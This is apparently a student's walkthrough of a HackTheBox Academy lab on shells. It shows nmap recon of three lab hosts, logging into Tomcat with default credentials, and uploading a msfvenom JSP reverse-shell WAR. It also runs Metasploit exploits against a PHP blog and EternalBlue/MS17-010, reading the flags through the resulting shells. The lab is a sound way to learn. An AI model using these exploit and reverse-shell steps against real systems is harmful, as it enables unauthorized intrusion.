# What we know

![[Screenshot 2026-12-08 at 1.11.21 AM.png]]![[Screenshot 2026-12-08 at 1.12.15 AM.png]]

# Summary
- 3 Hosts
- Each different IP
- Each got different vector to attack

---
# Question 1

- Start with RDP the foothold first. 

```bash
xfreerdp3 /v:10.129.244.10 /u:htb-student /p:HTB_@cademy_stdnt!  
```

- The problem with RDP is its a bit laggy. So we can try start a SSH in the foothold machine and then connect it with our attack machine. 

### Connect through SSH
```bash
# Inside the foothold
# The password the same like rdp 
systemctl start ssh

# Our attack machine
# Im using port forwarding because i want to open my firefox from my machine
# So its basically forwarding to my SOCKS5 proxy
ssh -D 1080 htb-student@10.129.244.10
```

- Once connected, we recon with [[Nmap]]

```bash
nmap -sC -sV 172.16.1.11

# Example Output

PORT     STATE SERVICE       VERSION
80/tcp   open  http          Microsoft IIS httpd 10.0
| http-methods: 
|_  Potentially risky methods: TRACE
|_http-title: Inlanefreight Server Status
|_http-server-header: Microsoft-IIS/10.0
135/tcp  open  msrpc         Microsoft Windows RPC
139/tcp  open  netbios-ssn   Microsoft Windows netbios-ssn
445/tcp  open  microsoft-ds  Windows Server 2019 Standard 17763 microsoft-ds
515/tcp  open  printer       Microsoft lpd
1801/tcp open  msmq?
2103/tcp open  msrpc         Microsoft Windows RPC
2105/tcp open  msrpc         Microsoft Windows RPC
2107/tcp open  msrpc         Microsoft Windows RPC
3389/tcp open  ms-wbt-server Microsoft Terminal Services
| ssl-cert: Subject: commonName=shells-winsvr
| Not valid before: 2026-12-06T17:10:26
|_Not valid after:  2027-06-07T17:10:26
|_ssl-date: 2026-12-07T17:19:46+00:00; +57s from scanner time.
| rdp-ntlm-info: 
|   Target_Name: SHELLS-WINSVR
|   NetBIOS_Domain_Name: SHELLS-WINSVR
|   NetBIOS_Computer_Name: SHELLS-WINSVR
|   DNS_Domain_Name: shells-winsvr
|   DNS_Computer_Name: shells-winsvr
|   Product_Version: 10.0.17763
|_  System_Time: 2026-12-07T17:19:40+00:00
8080/tcp open  http          Apache Tomcat 10.0.11
|_http-title: Apache Tomcat/10.0.11
|_http-favicon: Apache Tomcat
|_http-open-proxy: Proxy might be redirecting requests
Service Info: OSs: Windows, Windows Server 2008 R2 - 2012; CPE: cpe:/o:microsoft:windows

Host script results:
|_clock-skew: mean: 1h36m56s, deviation: 3h34m39s, median: 56s
| smb-security-mode: 
|   account_used: guest
|   authentication_level: user
|   challenge_response: supported
|_  message_signing: disabled (dangerous, but default)
| smb2-time: 
|   date: 2026-12-07T17:19:40
|_  start_date: N/A
| smb2-security-mode: 
|   3.1.1: 
|_    Message signing enabled but not required
| smb-os-discovery: 
|   OS: Windows Server 2019 Standard 17763 (Windows Server 2019 Standard 6.3)
|   Computer name: shells-winsvr
|   NetBIOS computer name: SHELLS-WINSVR\x00
|   Workgroup: WORKGROUP\x00
|_  System time: 2026-12-07T09:19:40-08:00
|_nbstat: NetBIOS name: SHELLS-WINSVR, NetBIOS user: <unknown>, NetBIOS MAC: a2:de:ad:24:7d:fd (unknown)

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 60.59 seconds

```

---
# Question 2

- Set your attack machine foxyproxy incase u didnt set it up yet and enable it

![[Screenshot 2026-12-13 at 4.42.23 PM.png]]

- Visit the webpage with firefox 

```bash
http://172.16.1.11:8080
```

![[Screenshot 2026-12-09 at 2.59.41 PM.png]]

- Now when you click the Manager App. The webpage will ask for credentials.
- The webpage itself looks like newly installed. We can try our luck with Apache Tomcat default creds.
- [Default creds Apache Tomcat](https://gist.github.com/0xRar/70aae102af56495b7be51486d363c4bd) 

![[Screenshot 2026-12-09 at 3.09.24 PM.png]]

- Once we in. Scroll down and we noticed a place for us to upload our payload.
- A quick google on what language Apache Tomcat is written with will help us to decide what kind of payload we need to craft

```bash
msfvenom -p java/jsp_shell_reverse_tcp LHOST=172.16.1.5 LPORT=443 -f war > 2.war   

# Incase you wondering why 172.16.1.5 its because this is the internal network ip address that we connect to other host
# The ip address we RDP earlier is the machine ip address 
```
- To check the internal network ip address. Inside the foothold ssh

```bash
ip a

# Example Output

1: lo: <LOOPBACK,UP,LOWER_UP> mtu 65536 qdisc noqueue state UNKNOWN group default qlen 1000
    link/loopback 00:00:00:00:00:00 brd 00:00:00:00:00:00
    inet 127.0.0.1/8 scope host lo
       valid_lft forever preferred_lft forever
    inet6 ::1/128 scope host 
       valid_lft forever preferred_lft forever
2: ens192: <BROADCAST,MULTICAST,UP,LOWER_UP> mtu 1500 qdisc mq state UP group default qlen 1000
    link/ether a2:de:ad:df:32:aa brd ff:ff:ff:ff:ff:ff
    altname enp11s0
    inet 10.129.204.126/16 brd 10.129.255.255 scope global dynamic ens192
       valid_lft 2948sec preferred_lft 2948sec
    inet6 dead:beef::a0de:adff:fedf:32aa/64 scope global dynamic mngtmpaddr 
       valid_lft 86400sec preferred_lft 14400sec
    inet6 fe80::a0de:adff:fedf:32aa/64 scope link 
       valid_lft forever preferred_lft forever
3: ens224: <BROADCAST,MULTICAST,UP,LOWER_UP> mtu 1500 qdisc mq state UP group default qlen 1000
    link/ether a2:de:ad:5f:72:26 brd ff:ff:ff:ff:ff:ff
    altname enp19s0
    inet 172.16.1.5/23 brd 172.16.1.255 scope global ens224
       valid_lft forever preferred_lft forever
    inet6 fe80::a0de:adff:fe5f:7226/64 scope link 
       valid_lft forever preferred_lft forever
4: docker0: <NO-CARRIER,BROADCAST,MULTICAST,UP> mtu 1500 qdisc noqueue state DOWN group default 
    link/ether 02:42:b4:30:be:0d brd ff:ff:ff:ff:ff:ff
    inet 172.17.0.1/16 brd 172.17.255.255 scope global docker0
       valid_lft forever preferred_lft forever

```
- ens192 is the one we rdp to ssh
- ens224 is the internal network. The reason is because its in the same subnet with the other host. 
- Now upload the .war file and start a listener from our ssh foothold

```bash
sudo nc -nlvp 443
```

![[Screenshot 2026-12-13 at 4.52.18 PM.png]]

- Once you start a listener, visit the file you upload earlier and wait you getting the shell

```bash
[sudo] password for htb-student: 
listening on [any] 443 ...
channel 3: open failed: connect failed: Temporary failure in name resolution
channel 4: open failed: connect failed: Temporary failure in name resolution
connect to [172.16.1.5] from (UNKNOWN) [172.16.1.11] 49789
Microsoft Windows [Version 10.0.17763.2114]
(c) 2018 Microsoft Corporation. All rights reserved.

C:\Program Files (x86)\Apache Software Foundation\Tomcat 10.0>
C:\Program Files (x86)\Apache Software Foundation\Tomcat 10.0>cd \Shares
cd \Shares

C:\Shares>dir
dir
 Volume in drive C has no label.
 Volume Serial Number is 2683-3D37

 Directory of C:\Shares

09/22/2021  12:22 PM    <DIR>          .
09/22/2021  12:22 PM    <DIR>          ..
09/22/2021  12:24 PM    <DIR>          dev-share
               0 File(s)              0 bytes
               3 Dir(s)  26,683,162,624 bytes free

```
- Change directories to Shares and u will get your answer

---
# Question 3
- Now we going to host 2
- Start with recon for host 2

```bash
nmap -sC -sV blog.inlanefreight.local

# Example Output
Starting Nmap 7.92 ( https://nmap.org ) at 2026-12-09 08:14 EST
Nmap scan report for blog.inlanefreight.local (172.16.1.12)
Host is up (0.040s latency).
Not shown: 998 closed tcp ports (conn-refused)
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 8.2p1 Ubuntu 4ubuntu0.3 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   3072 f6:21:98:29:95:4c:a4:c2:21:7e:0e:a4:70:10:8e:25 (RSA)
|   256 6c:c2:2c:1d:16:c2:97:04:d5:57:0b:1e:b7:56:82:af (ECDSA)
|_  256 2f:8a:a4:79:21:1a:11:df:ec:28:68:c2:ff:99:2b:9a (ED25519)
80/tcp open  http    Apache httpd 2.4.41 ((Ubuntu))
| http-robots.txt: 1 disallowed entry 
|_/
|_http-title: Inlanefreight Gabber
|_http-server-header: Apache/2.4.41 (Ubuntu)
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel


```

---
# Question 4
- Once we recon lets visit the webpage 
- http://blog.inlanefreight.local
- Try scroll down a bit we discover that the blog page is vulnerable with 50064
- A quick google of it we discover it was written in PHP

![[Screenshot 2026-12-09 at 9.20.12 PM.png]]

---
# Question 5 
- From our attacker machine. We start msfconsole and use 50064.rb

```bash
msfconsole

use 50064.rb
show options

msf6 exploit(50064) > set RHOSTS 172.16.1.12
RHOSTS => 172.16.1.12
msf6 exploit(50064) > set USERNAME admin
USERNAME => admin
msf6 exploit(50064) > set PASSWORD admin123!@#
PASSWORD => admin123!@#
msf6 exploit(50064) > set VHOST blog.inlanefreight.local
VHOST => blog.inlanefreight.htb
msf6 exploit(50064) > run
```

- You can get all these credentials from hint

```bash
# Example output

[*] Got CSRF token: 7997f48dff
[*] Logging into the blog...
[+] Successfully logged in with admin
[*] Uploading shell...
[+] Shell uploaded as data/i/4qiY.php
[+] Payload successfully triggered !
[*] Started bind TCP handler against 172.16.1.12:4444
[*] Sending stage (39282 bytes) to 172.16.1.12
[*] Meterpreter session 1 opened (0.0.0.0:0 -> 172.16.1.12:4444) at 2026-12-14 03:41:37 -0500

meterpreter > 
```

- Now go to the directories. 

```bash

meterpreter > shell
Process 1733 created.
Channel 0 created.
cd /customscripts/flag.txt
/bin/sh: 1: cd: can't cd to /customscripts/flag.txt

cd /customscripts
ls
flag.txt
cat flag.txt
B1nD_Shells_r_cool
```

---
# Question 6
- Now we move on to host 3. we nmap host 3 

```bash
nmap -sC -sV 172.16.1.13

# Example output
Nmap scan report for 172.16.1.13
Host is up (0.035s latency).
Not shown: 996 closed tcp ports (conn-refused)
PORT    STATE SERVICE      VERSION
80/tcp  open  http         Microsoft IIS httpd 10.0
| http-methods: 
|_  Potentially risky methods: TRACE
|_http-server-header: Microsoft-IIS/10.0
|_http-title: 172.16.1.13 - /
135/tcp open  msrpc        Microsoft Windows RPC
139/tcp open  netbios-ssn  Microsoft Windows netbios-ssn
445/tcp open  microsoft-ds Windows Server 2016 Standard 14393 microsoft-ds
Service Info: OSs: Windows, Windows Server 2008 R2 - 2012; CPE: cpe:/o:microsoft:windows

Host script results:
| smb2-security-mode: 
|   3.1.1: 
|_    Message signing enabled but not required
| smb2-time: 
|   date: 2026-12-14T08:49:30
|_  start_date: 2026-12-14T08:33:06
|_clock-skew: mean: 2h40m00s, deviation: 4h37m07s, median: 0s
|_nbstat: NetBIOS name: SHELLS-WINBLUE, NetBIOS user: <unknown>, NetBIOS MAC: a2:de:ad:bb:db:56 (unknown)
| smb-security-mode: 
|   account_used: <blank>
|   authentication_level: user
|   challenge_response: supported
|_  message_signing: disabled (dangerous, but default)
| smb-os-discovery: 
|   OS: Windows Server 2016 Standard 14393 (Windows Server 2016 Standard 6.3)
|   Computer name: SHELLS-WINBLUE
|   NetBIOS computer name: SHELLS-WINBLUE\x00
|   Workgroup: WORKGROUP\x00
|_  System time: 2026-12-14T00:49:30-08:00

```

--- 
# Question 7 
- This one i look at the hint. Its says  ` It has been known to make many a sysadmin feel Blue.` Its obvious its Eternal Blue
- Start metasploit again

```bash
msfconsole

msf6 > search eternal blue

Matching Modules
================

   #  Name                                      Disclosure Date  Rank     Check  Description
   -  ----                                      ---------------  ----     -----  -----------
   0  exploit/windows/smb/ms17_010_eternalblue  2017-03-14       average  Yes    MS17-010 EternalBlue SMB Remote Windows Kernel Pool Corruption
   1  exploit/windows/smb/ms17_010_psexec       2017-03-14       normal   Yes    MS17-010 EternalRomance/EternalSynergy/EternalChampion SMB Remote Windows Code Execution                                                     
   2  auxiliary/admin/smb/ms17_010_command      2017-03-14       normal   No     MS17-010 EternalRomance/EternalSynergy/EternalChampion SMB Remote Windows Command Execution                                                  
   3  auxiliary/scanner/smb/smb_ms17_010                         normal   No     MS17-010 SMB RCE Detection
   4  exploit/windows/smb/smb_doublepulsar_rce  2017-04-14       great    Yes    SMB DOUBLEPULSAR Remote Code Execution


Interact with a module by name or index. For example info 4, use 4 or use exploit/windows/smb/smb_doublepulsar_rce                                                                                                            

msf6 > use 1
[*] No payload configured, defaulting to windows/meterpreter/reverse_tcp
msf6 exploit(windows/smb/ms17_010_psexec) > 
```
- i use 1 

```bash
set rhosts 172.16.1.13
set lhost 172.16.1.5
run
```

```bash
meterpreter > shell
Process 1788 created.
Channel 1 created.
Microsoft Windows [Version 10.0.14393]
(c) 2016 Microsoft Corporation. All rights reserved.

C:\Windows\system32>type C:\Users\Administrator\Desktop\Skills-flag.txt
type C:\Users\Administrator\Desktop\Skills-flag.txt
One-H0st-Down!
```